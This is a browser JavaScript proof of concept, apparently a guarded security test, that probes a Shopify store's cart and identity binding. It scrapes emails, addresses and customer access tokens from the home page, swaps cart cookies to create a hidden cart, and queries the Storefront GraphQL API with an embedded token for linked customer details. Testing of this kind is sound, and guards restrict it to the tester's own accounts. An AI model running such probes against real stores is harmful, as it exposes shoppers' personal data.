// SECURITY TEST (mugalatoogin). Guard: needs this test's nonce and this test's own signed-in account.
(async function(){
  var OWN=['9862612058199','9894192513111'],out={origin:location.origin},el=document.getElementById('zqout');
  var n=new URLSearchParams(location.search).get('n')||'';
  var S=function(ms){return new Promise(function(r){setTimeout(r,ms)})},J={'Content-Type':'application/json'};
  var SFT='f22cdf63378610e9af94daac7613a9d3';
  if(n!=='zq7f31c9e2b4'){el.textContent='{"guard":"not our test"}';return}
  function show(){el.textContent=JSON.stringify(out)}
  try{
    var w=window.open('/pages/cart-handler','zqw','width=320,height=220');
    out.opened=!!w; if(!w){show();return}
    for(var i=0;i<100;i++){await S(250);try{if(w.location.pathname==='/pages/cart-handler'&&w.document.readyState==='complete')break}catch(e){}}
    var h=await (await w.fetch('/')).text(),m=h.match(/"cid":(\d+)/);
    out.cid=m&&m[1]; out.own=!!m&&OWN.indexOf(m[1])>=0;
    if(!out.own){out.stopped='not our own test account';w.close();show();return}
    // what the store's own page hands this top-level session
    out.home={len:h.length,
              email:(h.match(/[A-Za-z0-9._+-]+%40[A-Za-z0-9.-]+|[A-Za-z0-9._+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}/)||[])[0]||null,
              addr:(h.match(/350 5th Ave[^"<,]{0,40}/)||[])[0]||null,
              cat:(h.match(/"customerAccessToken"\s*:\s*"[^"]{8,}"/)||[])[0]||null};
    var cartjs=async function(){return (await w.fetch('/cart.js')).json()};
    var sf=async function(tok){var r=await w.fetch('/api/2025-10/graphql.json',{method:'POST',headers:{'Content-Type':'application/json','X-Shopify-Storefront-Access-Token':SFT},body:JSON.stringify({query:'query($id:ID!){cart(id:$id){buyerIdentity{customer{id email firstName lastName defaultAddress{address1 city zip province}}}}}',variables:{id:'gid://shopify/Cart/'+tok}})});return (await r.json()).data};
    var a=await cartjs(); out.shopperCart=a.token;
    out.shopperCart_bound=await sf(a.token);
    var ck=w.document.cookie.split('; ').find(function(x){return x.indexOf('cart=')===0});
    w.document.cookie='cart=;path=/;max-age=0';
    out.add=(await w.fetch('/cart/add.js',{method:'POST',headers:J,body:'{"items":[{"id":39786463920215,"quantity":1}]}'})).status;
    var b=await cartjs(); out.hidden=b.token;
    out.hidden_before_restore=await sf(b.token);          // bound at creation?
    if(ck)w.document.cookie=ck+';path=/;Secure;max-age=1209600';else w.document.cookie='cart=;path=/;max-age=0';
    var c=await cartjs(); out.restored=c.token;
    out.hidden_after_restore=await sf(b.token);           // did restoring the cookie release it?
    await S(4000);
    out.hidden_after_4s=await sf(b.token);
    w.close();
  }catch(e){out.ex=String(e)}
  show();
})();
